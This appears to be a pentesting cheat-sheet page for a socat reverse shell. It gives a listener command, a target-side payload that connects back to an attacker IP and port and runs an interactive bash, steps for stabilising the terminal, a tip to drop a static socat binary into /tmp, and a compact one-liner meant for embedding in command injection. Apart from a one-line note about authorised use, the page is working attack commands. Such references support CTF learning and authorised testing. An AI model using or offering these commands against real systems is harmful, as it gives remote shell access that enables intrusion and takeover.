# socat Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

If `socat` is on both machines, this hands you a fully interactive TTY from the start, with no upgrade dance afterward. It is the fastest path to a usable session when the binary is available.

## Usage
Start the socat listener on your local box. This replaces the netcat listener.

```bash
socat file:`tty`,raw,echo=0 TCP-LISTEN:PORT
```

Fill in your IP and port, then run the payload on the target.

```bash
socat TCP:IP:PORT EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

## Stabilization
The `pty,stderr,setsid,sigint,sane` options already allocate a proper TTY with working job control and signals, so the session is interactive on arrival. If `less`, `vim`, or clearing look wrong, set the terminal type and size.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

Read your real values with `stty -a` in a separate local terminal.

If the target has no `socat`, transfer a static build to a writable directory such as `/tmp` and call it with its full path.

## Injection use

The full-TTY carrier an injected reverse shell calls when you want an interactive session with no upgrade dance. Compact single line to embed:

```bash
socat TCP:IP:PORT EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

Listen with:

```bash
socat file:`tty`,raw,echo=0 TCP-LISTEN:PORT
```
